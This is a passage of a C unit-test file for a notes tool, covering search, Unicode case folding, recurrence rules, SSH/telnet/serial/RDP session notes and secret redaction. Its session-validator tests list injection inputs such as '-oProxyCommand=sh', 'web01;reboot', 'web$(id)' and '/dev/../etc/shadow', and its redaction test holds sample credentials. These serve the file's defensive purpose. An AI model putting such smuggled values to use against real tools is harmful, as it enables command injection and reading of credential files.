    CHECK(have_when && !have_at, "date links, not date & time ones");
    StrVec names = {0};
    IdxVec counts = {0}, kinds = {0};
    vault_props(&v, &names, &counts, &kinds);
    CHECK(names.len == 7 && strcmp(names.items[6], "year") == 0 && counts.items[6] == 2 &&
          kinds.items[6] == PROP_TEXT, "vault_props: names, counts, declared type");
    sv_free(&names);
    iv_free(&counts);
    iv_free(&kinds);
    vault_free(&v);
    snprintf(p, sizeof p, "%s/A.md", dir); unlink(p);
    snprintf(p, sizeof p, "%s/B.md", dir); unlink(p);
    snprintf(p, sizeof p, "%s/daily/2026-12-01.md", dir); unlink(p);
    snprintf(p, sizeof p, "%s/daily", dir); rmdir(p);
    snprintf(p, sizeof p, "%s/.obsidian/types.json", dir); unlink(p);
    snprintf(p, sizeof p, "%s/.obsidian", dir); rmdir(p);
    rmdir(dir);
}

static void test_search(void)
{
    IdxVec h = {0};
    search_hits("Foo foo FOO fo", "foo", &h);
    CHECK(h.len == 6 && h.items[0] == 0 && h.items[1] == 3 && h.items[2] == 4 &&
          h.items[4] == 8 && h.items[5] == 11, "search_hits found %zu", h.len / 2);
    h.len = 0;
    search_hits("aaaa", "aa", &h);
    CHECK(h.len == 4, "hits do not overlap: %zu", h.len / 2);
    h.len = 0;
    search_hits("Un \xC3\x89T\xC3\x89 et un \xC3\xA9t\xC3\xA9", "\xC3\xA9t\xC3\xA9", &h);
    CHECK(h.len == 4 && h.items[0] == 3 && h.items[1] == 8, "accented hits: %zu", h.len / 2);
    h.len = 0;
    search_hits("x \xC5\xBFtar y", "STAR", &h);      /* long s: 2 bytes for 1 */
    CHECK(h.len == 2 && h.items[0] == 2 && h.items[1] == 7,
          "match longer than query: %zu..%zu", h.len ? h.items[0] : 0, h.len ? h.items[1] : 0);
    h.len = 0;
    search_hits("abc", "", &h);
    CHECK(h.len == 0, "empty query finds nothing");
    iv_free(&h);

    CHECK(fuzzy_score("Daily Notes", "dn") != FUZZY_NONE, "subsequence matches");
    CHECK(fuzzy_score("Daily Notes", "nd") == FUZZY_NONE, "order matters");
    CHECK(fuzzy_score("Ideas", "") == 0, "empty query scores 0");
    CHECK(fuzzy_score("Ideas", "ideas") > fuzzy_score("Ideas and more", "ideas"),
          "exact beats longer");
    CHECK(fuzzy_score("C Notes", "cn") > fuzzy_score("archive", "cn") ||
          fuzzy_score("archive", "cn") == FUZZY_NONE, "word starts win");
    CHECK(fuzzy_score("projects/C Notes", "c notes") != FUZZY_NONE, "spaces ignored");
    CHECK(fuzzy_score("Home", "homes") == FUZZY_NONE, "longer query fails");
    CHECK(search_is_tag("#a") && !search_is_tag("#") && !search_is_tag("a#"),
          "tag query detection");
}

static void test_casefold(void)
{
    /* French, German, Spanish, Polish, Czech, Vietnamese */
    CHECK(str_ieq("CAF\xC3\x89", "caf\xC3\xA9"), "CAFÉ = café");
    CHECK(str_ieq("\xC3\x9C" "ber", "\xC3\xBC" "BER"), "Über = üBER");
    CHECK(str_ieq("A\xC3\x91O", "a\xC3\xB1o"), "AÑO = año");
    CHECK(str_ieq("\xC5\x81\xC3\x93" "D\xC5\xB9", "\xC5\x82\xC3\xB3" "d\xC5\xBA"), "ŁÓDŹ = łódź");
    CHECK(str_ieq("\xC4\x8C" "ESK\xC3\x9D", "\xC4\x8D" "esk\xC3\xBD"), "ČESKÝ = český");
    CHECK(str_ieq("TI\xE1\xBA\xBENG", "ti\xE1\xBA\xBFng"), "TIẾNG = tiếng");
    /* Greek with final sigma, Cyrillic, Armenian */
    CHECK(str_ieq("\xCE\x9F\xCE\x94\xCE\x9F\xCE\xA3", "\xCE\xBF\xCE\xB4\xCE\xBF\xCF\x82"),
          "ΟΔΟΣ = οδος (final sigma)");
    CHECK(str_ieq("\xD0\x9F\xD0\xA0\xD0\x98\xD0\x92\xD0\x95\xD0\xA2",
                  "\xD0\xBF\xD1\x80\xD0\xB8\xD0\xB2\xD0\xB5\xD1\x82"), "ПРИВЕТ = привет");
    CHECK(str_ieq("\xD4\xB2\xD4\xB1\xD5\x80", "\xD5\xA2\xD5\xA1\xD5\xB0"), "ԲԱՀ = բահ");
    /* things that must stay different */
    CHECK(!str_ieq("stra\xC3\x9F" "e", "STRASSE"), "ß is not SS (simple folding)");
    CHECK(str_ieq("\xE1\xBA\x9E", "\xC3\x9F"), "capital ẞ = ß");
    CHECK(!str_ieq("\xC4\xB1", "i"), "dotless ı is not i");
    CHECK(!str_ieq("cafe", "caf\xC3\xA9"), "accents still matter: cafe != café");
    CHECK(!str_ieq("a\xFF", "a\xFE"), "invalid bytes compare as themselves");
    CHECK(str_ieq("a\xFF", "A\xFF"), "invalid byte equals itself");
    CHECK(!str_ieq("abc", "ab"), "prefix is not equal");

    char *l = str_lower("\xC3\x80\xC3\x89\xC3\x8E Abc \xE2\x84\xAA");   /* ÀÉÎ Abc K(kelvin) */
    CHECK(strcmp(l, "\xC3\xA0\xC3\xA9\xC3\xAE abc k") == 0, "str_lower: %s", l);
    free(l);
    CHECK(str_icmp("\xC3\x89t\xC3\xA9", "\xC3\xA9T\xC3\x89") == 0, "icmp equal");
    CHECK(str_icmp("apple", "BANANA") < 0 && str_icmp("Zoo", "apple") > 0, "icmp order");

    size_t n;
    CHECK(str_istarts("Mod\xC3\x88les/x", "mod\xC3\xA8les", &n) && n == 8, "istarts accented");
    CHECK(!str_istarts("Mo", "Model", &n), "istarts too short");
    CHECK(str_ieq_n("Caf\xC3\xA9 extra", 5, "CAF\xC3\x89"), "ieq_n");
    CHECK(str_ifind("abc", "", &n) != NULL && n == 0, "empty needle");
    CHECK(str_ifind("ab", "abc", &n) == NULL, "needle longer than haystack");

    CHECK(fuzzy_score("\xC3\x89t\xC3\xA9 2026", "\xC3\xA9t") != FUZZY_NONE, "fuzzy: ét finds Été");
    CHECK(fuzzy_score("\xC3\x89t\xC3\xA9 2026", "ete") != FUZZY_NONE, "fuzzy: accents are ignored, so ete finds \xC3\x89t\xC3\xA9");

    StrVec v = {0};
    links_parse("[[Caf\xC3\xA9]] and [[CAF\xC3\x89]]", &v);
    CHECK(v.len == 1, "links differing only in case are one link: %zu", v.len);
    sv_free(&v);

    unsigned cp;
    CHECK(utf8_decode("\xC0\x80", &cp) == 1 && cp == UTF8_INVALID + 0xC0, "overlong rejected");
    CHECK(utf8_decode("\xED\xA0\x80", &cp) == 1, "surrogate rejected");
    CHECK(utf8_decode("\xF4\x90\x80\x80", &cp) == 1, "past U+10FFFF rejected");
    CHECK(utf8_decode("\xE2\x82", &cp) == 1, "truncated rejected");
    CHECK(utf8_decode("\xF0\x9F\x98\x80", &cp) == 4 && cp == 0x1F600, "emoji decoded");
}

static int rule_of(const char *s, Rule *r)
{
    return rule_parse(s, strlen(s), r);
}

/* next date after `after` for rule s counted from anchor */
static void next_is(const char *s, int after, int anchor, int want)
{
    Rule r;
    if (rule_of(s, &r) != 0) {
        CHECK(0, "rule '%s' did not parse", s);
        return;
    }
    int got = rule_next(&r, after, anchor);
    CHECK(got == want, "next('%s', after %d, from %d) = %d, want %d", s, after, anchor, got, want);
}

static void test_recur(void)
{
    /* calendar arithmetic, checked against known dates */
    CHECK(ymd_to_days(19700101) == 0, "epoch");
    CHECK(ymd_weekday(20261127) == 4, "2026-11-27 is a Friday");
    CHECK(ymd_weekday(20000101) == 5, "2000-01-01 was a Saturday");
    CHECK(ymd_add_days(20240228, 1) == 20240229 && ymd_add_days(20240229, 1) == 20240301,
          "leap day 2024");
    CHECK(ymd_add_days(21000228, 1) == 21000301, "2100 is not a leap year");
    CHECK(ymd_add_days(20261231, 1) == 20270101 && ymd_add_days(20270101, -1) == 20261231,
          "year boundary");
    int ok = 1;
    for (long d = -354000; d < 2932000; d += 97)    /* round trip, years 1000-9999 */
        ok &= ymd_to_days(days_to_ymd(d)) == d;
    CHECK(ok, "days <-> date round trip");

    Rule r;
    const char *bad[] = { "", "every", "sometimes", "every 0 days", "every 2 day",
                          "every days", "every week on funday", "every month on the 32nd",
                          "every day on monday", "every 1000 days", "every month on mon" };
    for (size_t i = 0; i < sizeof bad / sizeof bad[0]; i++)
        CHECK(rule_of(bad[i], &r) != 0, "'%s' rejected", bad[i]);

    /* days */
    next_is("every day", 20261129, 20261129, 20261130);
    next_is("daily", 20261231, 0, 20270101);
    next_is("Every 3 days", 20261129, 20261129, 20261202);
    next_is("every 3 days", 20261205, 20261129, 20261208);  /* keeps the 3-day rhythm */
    /* weeks */
    next_is("every weekday", 20261127, 0, 20261130);         /* Fri -> Mon */
    next_is("weekends", 20261127, 0, 20261128);              /* Fri -> Sat */
    next_is("every week", 20261127, 20261127, 20261204);     /* due date's weekday */
    next_is("every week on mon, wed, fri", 20261130, 0, 20261202);
    next_is("mon, wed, fri", 20261127, 0, 20261130);
    next_is("Tuesday and Thursday", 20261201, 0, 20261203);
    next_is("every 2 weeks", 20261127, 20261127, 20261211);
    next_is("every 2 weeks on monday", 20261130, 20261130, 20261214);
    /* months */
    next_is("every month on the 1st", 20261201, 20261201, 20270101);
    next_is("monthly", 20261115, 20261115, 20261215);
    next_is("every month on the 31st", 20270131, 0, 20270228);   /* short month: last day */
    next_is("every month", 20270131, 20270131, 20270228);
    next_is("every month on the last day", 20240131, 0, 20240229);
    next_is("every 3 months on the 1st", 20261201, 20261201, 20270301);
    /* years */
    next_is("every year", 20241129, 20241129, 20251129);
    next_is("yearly", 20240229, 20240229, 20250228);             /* Feb 29 -> 28 */
    next_is("every 2 years", 20261129, 20261129, 20281129);

    CHECK(rule_of("every day when done", &r) == 0 && r.when_done, "when done");
    CHECK(rule_of("every day", &r) == 0 && rule_standalone(&r), "daily stands alone");
    CHECK(rule_of("every week", &r) == 0 && !rule_standalone(&r), "weekly needs a date");
    CHECK(rule_of("every 2 days", &r) == 0 && !rule_standalone(&r), "every 2 days needs a date");
    CHECK(rule_of("every month on the 1st", &r) == 0 && rule_standalone(&r), "monthly on 1st stands alone");
    CHECK(rule_of("mon, wed, fri", &r) == 0 && rule_on(&r, 20261130) && !rule_on(&r, 20261201) &&
          rule_on(&r, 20261202), "rule_on weekdays");
    CHECK(rule_of("weekdays", &r) == 0 && !rule_on(&r, 20261128) && rule_on(&r, 20261127),
          "rule_on weekdays/weekend");
    CHECK(rule_of("every month on the 1st", &r) == 0 && rule_on(&r, 20270101) &&
          !rule_on(&r, 20270102), "rule_on month day");
}

static int str_is(char *got, const char *want)
{
    int ok = got && !strcmp(got, want);
    if (!ok)
        printf("  got: [%s]\n  want: [%s]\n", got ? got : "(null)", want);
    free(got);
    return ok;
}

static void test_hosts(void)
{
    char name[64];
    hosts_name("ann@web01", name, sizeof name);
    CHECK(!strcmp(name, "web01"), "host name without the user");
    hosts_name("db2", name, sizeof name);
    CHECK(!strcmp(name, "db2"), "plain host name");

    const char *conf = "/tmp/cnotes-unit-sshconf";
    FILE *f = fopen(conf, "w");
    fputs("Host web01 web02\n  HostName 10.0.0.1\nhost *.lan\nHost=db\n"
          "  # Host commented\nMatch all\nHost !bad jump # a comment\n", f);
    fclose(f);
    StrVec hs = {0};
    hosts_list(conf, NULL, "hosts", &hs);
    CHECK(hs.len == 4 && !strcmp(hs.items[0], "db") && !strcmp(hs.items[1], "jump") &&
          !strcmp(hs.items[3], "web02"), "hosts from ssh config: %zu", hs.len);
    sv_free(&hs);
    unlink(conf);

    CHECK(str_is(hosts_set_prop("# Web\n", "host", "web01"), "---\nhost: web01\n---\n# Web\n"),
          "frontmatter added");
    CHECK(str_is(hosts_set_prop("---\nhost: a\nlast_connected: 1\n---\nx\n", "last_connected", "2"),
                 "---\nhost: a\nlast_connected: 2\n---\nx\n"), "property replaced");
    CHECK(str_is(hosts_set_prop("---\ntags:\n  - a\n  - b\nz: 1\n---\n", "tags", "c"),
                 "---\ntags: c\nz: 1\n---\n"), "list property replaced");
    CHECK(str_is(hosts_set_prop("---\nhost: a\n---\nx\n", "seen", "y"),
                 "---\nhost: a\nseen: y\n---\nx\n"), "property added");

    CHECK(str_is(hosts_add_visit("# web01\n", "2026-11-30 14:05", NULL),
                 "# web01\n\n## 2026-11-30 14:05\n"), "visit heading");
    CHECK(str_is(hosts_add_visit("# web01\n\n", "D", "Log: [[x]]"),
                 "# web01\n\n## D\n\nLog: [[x]]\n"), "visit with a line under it");
    CHECK(str_is(hosts_add_block("## D\n", "$ uptime\n up 3 days\n\n\n"),
                 "## D\n\n```\n$ uptime\n up 3 days\n```\n"), "screen added as a block");
    CHECK(str_is(hosts_add_block("x", "a ``` b"), "x\n\n````\na ``` b\n````\n"),
          "longer fence around backticks");

    const char *rb = "# Fix\n\n```sh\n$ sudo systemctl restart nginx\n# check it\n\n"
                     "systemctl status nginx\n```\ntext\n~~~\nuptime\n";
    size_t a, b;
    CHECK(hosts_code_block(rb, 5, &a, &b) == 0 && a == 4 && b == 7, "block around a line: %zu-%zu", a, b);
    CHECK(hosts_code_block(rb, 3, &a, &b) == 0 && a == 4 && b == 7, "on the opening fence");
    CHECK(hosts_code_block(rb, 9, &a, &b) == -1, "text after a block is not in it");
    CHECK(hosts_code_block(rb, 11, &a, &b) == 0 && a == 11 && b == 11, "unclosed block runs to the end");
    CHECK(hosts_code_block(rb, 1, &a, &b) == -1, "heading not in a block");
    StrVec cmds = {0};
    hosts_commands(rb, 4, 7, &cmds);
    CHECK(cmds.len == 2 && !strcmp(cmds.items[0], "sudo systemctl restart nginx") &&
          !strcmp(cmds.items[1], "systemctl status nginx"), "commands without prompts or comments");
    sv_free(&cmds);
    hosts_commands(rb, 3, 8, &cmds);
    CHECK(cmds.len == 2, "fence lines are not commands");
    sv_free(&cmds);

    LogClean lc = {0};
    Buf out = {0};
    const char *raw = "\033]0;ann@web01: ~\a\033[01;32mann@web01\033[00m:~$ upd\bt\btime\r\n"
                      " 14:05 up 3 days\r\n10%\r50%\r100%\r\n\033(Blast";
    logclean_feed(&lc, raw, 20, &out);
    logclean_feed(&lc, raw + 20, strlen(raw) - 20, &out);
    logclean_end(&lc, &out);
    CHECK(out.s && !strcmp(out.s, "ann@web01:~$ uptime\n 14:05 up 3 days\n100%\nlast\n"),
          "terminal output cleaned: [%s]", out.s ? out.s : "");
    buf_free(&out);
    LogClean lc2 = {0};                     /* cnotes ssh's own first line is not logged */
    raw = "Connecting to ann@web01... (Ctrl-C gives up)\r\nWelcome\r\n"
          "Connecting to x... (Ctrl-C gives up)\r\n";
    logclean_feed(&lc2, raw, strlen(raw), &out);
    logclean_end(&lc2, &out);
    CHECK(out.s && !strcmp(out.s, "Welcome\nConnecting to x... (Ctrl-C gives up)\n"),
          "only the first connecting line is dropped: [%s]", out.s ? out.s : "");
    buf_free(&out);

    /* sort keys order exactly as str_icmp, invalid bytes included */
    {
        static const char *const parts[] = { "a", "A", "z", "\xC3\xA9", "\xC3\x89", "e",
            "\xCE\xA3", "\xCF\x83", "\xCF\x82", "\xFF", "\x80", "\xE2\x82\xAC", "1", " ",
            "\xF0\x9F\x8E\x89", "\xC3", "ss", "\xC3\x9F", "_", "~" };
        size_t np = sizeof parts / sizeof parts[0], bad = 0;
        unsigned seed = 12345;
        for (int t = 0; t < 20000; t++) {
            char a1[64] = "", b1[64] = "";
            for (int k = 0, n = (int)((seed = seed * 1103515245 + 12345) >> 16) % 5; k < n; k++)
                strcat(a1, parts[((seed = seed * 1103515245 + 12345) >> 16) % np]);
            for (int k = 0, n = (int)((seed = seed * 1103515245 + 12345) >> 16) % 5; k < n; k++)
                strcat(b1, parts[((seed = seed * 1103515245 + 12345) >> 16) % np]);
            char *ka = str_fold_key(a1), *kb = str_fold_key(b1);
            int x = str_icmp(a1, b1), y = strcmp(ka, kb);
            bad += (x < 0) != (y < 0) || (x > 0) != (y > 0);
            free(ka);
            free(kb);
        }
        CHECK(bad == 0, "str_fold_key orders as str_icmp (%zu of 20000 pairs differ)", bad);
    }

    /* str_ifind's ASCII fast path finds what a character-by-character search
     * does, including characters that fold to ASCII (Kelvin sign, long s) */
    {
        static const char *const parts[] = { "k", "K", "\xE2\x84\xAA", "s", "S", "\xC5\xBF",
            "e", "\xC3\xA9", "r", "n", "l", " ", "\xFF", "\xC3" };
        static const char *const qs[] = { "ker", "KS", "s", "\xE2\x84\xAA" "e", "\xC3\x89", "rn l",
                                          "\xC5\xBF" "k" };
        size_t np = sizeof parts / sizeof parts[0], bad = 0;
        unsigned seed = 777;
        for (int t = 0; t < 20000; t++) {
            char h[128] = "";
            for (int k = 0, n = (int)((seed = seed * 1103515245 + 12345) >> 16) % 12; k < n; k++)
                strcat(h, parts[((seed = seed * 1103515245 + 12345) >> 16) % np]);
            const char *q = qs[t % (sizeof qs / sizeof qs[0])];
            size_t got_len = 0, want_len = 0;
            const char *got = str_ifind(h, q, &got_len), *want = NULL;
            for (const char *p = h; *p && !want; ) {      /* the slow way */
                if (str_istarts(p, q, &want_len))
                    want = p;
                unsigned cp;
                size_t n = utf8_decode(p, &cp);
                p += n ? n : 1;
            }
            bad += got != want || (got && got_len != want_len);
        }
        CHECK(bad == 0, "str_ifind's fast path agrees with the slow way (%zu of 20000 differ)", bad);
        size_t ml;
        CHECK(str_ifind("x \xE2\x84\xAA" "ernel", "kernel", &ml) != NULL && ml == 8,
              "a Kelvin sign still matches k");
    }

    /* saved sessions: what a host note may say, and what it may not */
    {
        /* tool: NULL for ssh's arguments, else that program's command line */
        static const struct { const char *fm; int ok; const char *tool, *args; } cases[] = {
            { "host: web01", 1, NULL, "web01" },
            { "host: ann@web01.corp\nport: 2222", 1, NULL, "-p 2222 ann@web01.corp" },
            { "host: 10.0.0.5\nuser: admin\nidentity: ~/.ssh/id work\njump: bastion,ops@gw:2200",
              1, NULL, "-i ~/.ssh/id work -J bastion,ops@gw:2200 admin@10.0.0.5" },
            { "host: \"fe80::1\"\nport: 22", 1, NULL, "-p 22 fe80::1" },
            { "host: lab1\nx11: yes", 1, NULL, "-X lab1" },
            { "host: lab1\nx11: off", 1, NULL, "lab1" },
            { "host: lab1\nx11: maybe", 0, NULL, NULL },
            { "host: -oProxyCommand=sh", 0, NULL, NULL },
            { "host: web01 -oProxyCommand=sh", 0, NULL, NULL },
            { "host: web01\nuser: -l", 0, NULL, NULL },
            { "host: \"web01;reboot\"", 0, NULL, NULL },
            { "host: web$(id)", 0, NULL, NULL },
            { "host: web01\nport: 0", 0, NULL, NULL },
            { "host: web01\nport: 65536", 0, NULL, NULL },
            { "host: web01\nport: 22 -o", 0, NULL, NULL },
            { "host: web01\nidentity: -F/tmp/evil", 0, NULL, NULL },
            { "host: web01\njump: -oProxyCommand=x", 0, NULL, NULL },
            { "host: web01\njump: gw,,x", 0, NULL, NULL },
            { "host: web01\njump: gw:99999", 0, NULL, NULL },
            { "host: .hidden", 0, NULL, NULL },
            { "protocol: gopher\nhost: x", 0, NULL, NULL },
            { "protocol: telnet\nhost: admin@con1\nport: 7003", 1, "telnet",
              "telnet -l admin con1 7003" },
            { "protocol: TELNET\nhost: con1", 1, "telnet", "telnet con1" },
            { "protocol: telnet\nhost: -x", 0, NULL, NULL },
            { "protocol: serial\ndevice: /dev/ttyUSB0\nbaud: 115200", 1, "picocom",
              "picocom -b 115200 /dev/ttyUSB0" },
            { "protocol: serial\ndevice: /dev/ttyS0", 1, "minicom", "minicom -D /dev/ttyS0 -b 9600" },
            { "protocol: serial\ndevice: /dev/ttyS0", 1, "screen", "screen /dev/ttyS0 9600" },
            { "protocol: serial\ndevice: /dev/serial/by-id/usb-FTDI_A1-if00\nbaud: 9600", 1,
              "/usr/bin/tio", "/usr/bin/tio -b 9600 /dev/serial/by-id/usb-FTDI_A1-if00" },
            { "protocol: serial", 0, NULL, NULL },
            { "protocol: serial\ndevice: /etc/passwd", 0, NULL, NULL },
            { "protocol: serial\ndevice: /dev/../etc/shadow", 0, NULL, NULL },
            { "protocol: serial\ndevice: /dev/-x", 0, NULL, NULL },
            { "protocol: serial\ndevice: /dev/tty$(id)", 0, NULL, NULL },
            { "protocol: serial\ndevice: /dev/ttyS0\nbaud: 9600 -s", 0, NULL, NULL },
            { "protocol: serial\ndevice: /dev/ttyS0\nbaud: 10", 0, NULL, NULL },
            { "protocol: serial\ndevice: /dev/ttyS0\nbaud: 9999999", 0, NULL, NULL },
            { "protocol: rdp\nhost: CORP-admin@win01\nport: 3390", 1, "xfreerdp",
              "xfreerdp /v:win01:3390 /u:CORP-admin" },
            { "protocol: rdp\nhost: ann@win01", 1, "remmina", "remmina -c rdp://ann@win01" },
            { "protocol: rdp\nhost: \"fe80::5\"", 1, "xfreerdp", "xfreerdp /v:[fe80::5]" },
            { "protocol: rdp\nhost: \"win;calc\"", 0, NULL, NULL },
            { "protocol: vnc\nhost: kiosk3\nport: 5901", 1, "vncviewer", "vncviewer kiosk3::5901" },
            { "protocol: vnc\nhost: kiosk3", 1, "remmina", "remmina -c vnc://kiosk3" },
        };
        size_t wrong = 0;
        for (size_t k = 0; k < sizeof cases / sizeof cases[0]; k++) {
            Note n;
            memset(&n, 0, sizeof n);
            n.rel = "hosts/x";
            props_parse(cases[k].fm, cases[k].fm + strlen(cases[k].fm), 2, &n.props);
            HostSession hs;
            char e2[300] = "";
            int ok = hosts_session(&n, "x", &hs, e2, sizeof e2) == 0;
            if (ok != cases[k].ok) {
                printf("  session case %zu (%s): %s\n", k, cases[k].fm, ok ? "accepted" : e2);
                wrong++;
            } else if (ok) {
                StrVec av = {0};
                if (cases[k].tool && hosts_session_command(&hs, cases[k].tool, &av, e2,
                                                           sizeof e2) != 0)
                    sv_push(&av, xstrdup(e2));
                else if (!cases[k].tool)
                    hosts_session_args(&hs, &av);
                Buf j = {0};
                for (size_t i = 0; i < av.len; i++) {
                    buf_adds(&j, i ? " " : "");
                    buf_adds(&j, av.items[i]);
                }
                if (strcmp(j.s ? j.s : "", cases[k].args)) {
                    printf("  session case %zu: args [%s]\n", k, j.s ? j.s : "");
                    wrong++;
                }
                buf_free(&j);
                sv_free(&av);
            } else if (!strstr(e2, "hosts/x")) {
                wrong++;                    /* the message names the note */
            }
            props_free(&n.props);
        }
        CHECK(wrong == 0, "hosts_session: %zu of %zu cases wrong", wrong,
              sizeof cases / sizeof cases[0]);

        {                                   /* what the Sessions view says */
            Note n;
            memset(&n, 0, sizeof n);
            n.rel = "hosts/x";
            const char *fm = "protocol: telnet\nhost: con1\nport: 7003";
            props_parse(fm, fm + strlen(fm), 2, &n.props);
            HostSession hs;
            char e2[300], where[700];
            CHECK(hosts_session(&n, "x", &hs, e2, sizeof e2) == 0, "telnet session (%s)", e2);
            hosts_session_where(&hs, where, sizeof where);
            CHECK(strstr(where, "con1:7003") && strstr(where, "unencrypted"),
                  "telnet is called unencrypted (%s)", where);
            props_free(&n.props);
            fm = "host: ops@lab1\njump: gw\nx11: yes";
            props_parse(fm, fm + strlen(fm), 2, &n.props);
            CHECK(hosts_session(&n, "x", &hs, e2, sizeof e2) == 0, "x11 session (%s)", e2);
            hosts_session_where(&hs, where, sizeof where);
            CHECK(strstr(where, "ops@lab1") && strstr(where, "gw") && strstr(where, "X11"),
                  "ssh where: target, jump, X11 (%s)", where);
            StrVec sf = {0};
            hosts_sftp_args(&hs, &sf);
            CHECK(sf.len == 3 && !strcmp(sf.items[0], "-J") && !strcmp(sf.items[2], "ops@lab1"),
                  "sftp: no -X, the jump and the target");
            sv_free(&sf);
            props_free(&n.props);
            CHECK(hosts_proto_parse("Serial") == PROTO_SERIAL && hosts_proto_parse("ftp") < 0 &&
                  !strcmp(hosts_proto_name(PROTO_VNC), "vnc"), "protocol names");
        }

        NewSession ns;
        char e3[200];
        CHECK(hosts_parse_new("work/admin@web01:2222", &ns, e3, sizeof e3) == 0 &&
              !strcmp(ns.folder, "work") && !strcmp(ns.name, "web01") &&
              !strcmp(ns.target, "admin@web01") && !strcmp(ns.port, "2222") &&
              ns.proto == PROTO_SSH, "hosts_parse_new: folder, user, host, port");
        CHECK(hosts_parse_new(" db1 ", &ns, e3, sizeof e3) == 0 && !ns.folder[0] &&
              !strcmp(ns.name, "db1") && !ns.port[0], "hosts_parse_new: just a host");
        CHECK(hosts_parse_new("fe80::1", &ns, e3, sizeof e3) == 0 && !ns.port[0] &&
              !strcmp(ns.target, "fe80::1"), "hosts_parse_new: an IPv6 address is not host:port");
        CHECK(hosts_parse_new("net/telnet://con1:7003", &ns, e3, sizeof e3) == 0 &&
              ns.proto == PROTO_TELNET && !strcmp(ns.name, "con1") && !strcmp(ns.port, "7003") &&
              !strcmp(ns.folder, "net"), "hosts_parse_new: telnet://");
        CHECK(hosts_parse_new("rdp://CORP-ann@win01", &ns, e3, sizeof e3) == 0 &&
              ns.proto == PROTO_RDP && !strcmp(ns.target, "CORP-ann@win01"),
              "hosts_parse_new: rdp://");
        CHECK(hosts_parse_new("net/serial:/dev/ttyUSB0@115200", &ns, e3, sizeof e3) == 0 &&
              ns.proto == PROTO_SERIAL && !strcmp(ns.device, "/dev/ttyUSB0") &&
              !strcmp(ns.baud, "115200") && !strcmp(ns.name, "ttyUSB0"),
              "hosts_parse_new: serial:DEVICE@BAUD");
        CHECK(hosts_parse_new("serial:/etc/passwd", &ns, e3, sizeof e3) == -1,
              "hosts_parse_new: serial needs a /dev device");
        CHECK(hosts_parse_new("serial:/dev/ttyS0@fast", &ns, e3, sizeof e3) == -1,
              "hosts_parse_new: serial baud is a number");
        CHECK(hosts_parse_new("gopher://x", &ns, e3, sizeof e3) == -1,
              "hosts_parse_new: unknown scheme");
        CHECK(hosts_parse_new("../x/web01", &ns, e3, sizeof e3) == -1,
              "hosts_parse_new: no .. folders");
        CHECK(hosts_parse_new("logs/web01", &ns, e3, sizeof e3) == -1,
              "hosts_parse_new: not into logs/");
        CHECK(hosts_parse_new("-oX=y", &ns, e3, sizeof e3) == -1, "hosts_parse_new: no options");
        CHECK(hosts_parse_new("web01:70000", &ns, e3, sizeof e3) == -1,
              "hosts_parse_new: port range");
    }

    /* redaction: secrets hidden, the rest kept */
    Redactor rd;
    char rerr[200];
    CHECK(redactor_init(&rd, 1, "internal-[0-9]+\n(id=)[a-z]+", rerr, sizeof rerr) == 0,
          "redactor: defaults and user patterns compile (%s)", rerr);
    const char *secrets =
        "mysql -u root --password=Hunter2! db\n"
        "export API_KEY=abc123def\n"
        "token: ghp_abcdefghijklmnopqrstuvwxyz0123456789AB\n"
        "aws AKIAIOSFODNN7EXAMPLE ok\n"
        "curl -H 'Authorization: Bearer eyJhbGciOiJI.eyJzdWIiOiIx.SflKxwRJSMeKKF2QT4fw'\n"
        "git clone https://ann:s3cret@example.com/repo.git\n"
        "-----BEGIN OPENSSH PRIVATE KEY-----\nb3BlbnNzaC1rZXktdjEAAAAA\n"
        "-----END OPENSSH PRIVATE KEY-----\n"
        "host internal-42 id=xyz uptime 3 days\n"
        "the word password alone, and token count 3\n"
        "snmp-server community s3cretRO RO\n"
        "enable secret 5 $1$abcd$EFGHijkl\n"
        "username admin privilege 15 secret 9 $9$xyzzy\n"
        " password 7 0822455D0A16\n"
        "tacacs-server key 7 1511021F0725\n"
        "    encrypted-password \"$6$saltsalt$hashhash\";\n"
        "Password expires in 5 days\n";
    size_t rl;
    char *red = redact(&rd, secrets, strlen(secrets), &rl);
    CHECK(!strstr(red, "Hunter2") && strstr(red, "--password=[redacted] db\n"),
          "redact: a password keeps its label: %s", red);
    CHECK(!strstr(red, "abc123def") && strstr(red, "export API_KEY=[redacted]\n"), "redact: API_KEY");
    CHECK(!strstr(red, "ghp_abc") && !strstr(red, "AKIAIOSFODNN7EXAMPLE") && strstr(red, "aws [redacted] ok"),
          "redact: GitHub and AWS keys");
    CHECK(!strstr(red, "SflKxw") && strstr(red, "Authorization: Bearer [redacted]"),
          "redact: bearer token: %s", red);
    CHECK(!strstr(red, "s3cret") && strstr(red, "https://ann:[redacted]@example.com/repo.git"),
          "redact: a URL's password, user and host kept: %s", red);
    CHECK(!strstr(red, "b3BlbnNz") && strstr(red, "[redacted]\n[redacted]\n[redacted]\n"),
          "redact: a private key block, every line");
    CHECK(strstr(red, "host [redacted] id=[redacted] uptime 3 days\n") != NULL,
          "redact: the user's patterns, with a kept group: %s", red);
    CHECK(strstr(red, "the word password alone, and token count 3\n") != NULL,
          "redact: words without a value are left alone");
    CHECK(!strstr(red, "s3cretRO") && strstr(red, "snmp-server community [redacted] RO\n") &&
          !strstr(red, "EFGHijkl") && strstr(red, "enable secret 5 [redacted]\n") &&
          !strstr(red, "xyzzy") && !strstr(red, "0822455D") && !strstr(red, "1511021F") &&
          strstr(red, "encrypted-password \"[redacted]\";") && !strstr(red, "hashhash"),
          "redact: a network device's secrets: %s", red);
    CHECK(strstr(red, "Password expires in 5 days\n") != NULL,
          "redact: a line that only starts with password is left alone");
    CHECK(rl == strlen(red), "redact: length");
    free(red);
    red = redact(&rd, "-----BEGIN RSA PRIVATE KEY-----\nMIIE", 37, &rl);
    free(red);
    red = redact(&rd, "pa\n-----END RSA PRIVATE KEY-----\nafter\n", 39, &rl);
    CHECK(!strcmp(red, "[redacted]\n[redacted]\nafter\n"), "redact: a key block across calls: %s", red);
    free(red);
    redactor_free(&rd);
    CHECK(redactor_init(&rd, 0, "(a)\\1", rerr, sizeof rerr) == -1 && strstr(rerr, "back-references"),
          "redactor: back-references refused");
    CHECK(redactor_init(&rd, 0, "([", rerr, sizeof rerr) == -1 && strstr(rerr, "not a valid pattern"),
          "redactor: a bad pattern is named");
    CHECK(redactor_init(&rd, 0, "", rerr, sizeof rerr) == 0, "redactor: none at all");
    red = redact(&rd, "password=x\n", 11, &rl);
    CHECK(!strcmp(red, "password=x\n"), "redact: defaults off: nothing hidden");
    free(red);
    redactor_free(&rd);

    Buf q = {0};
    hosts_shell_quote(&q, "it's");
    CHECK(!strcmp(q.s, "'it'\\''s'"), "shell quoting");
    buf_free(&q);
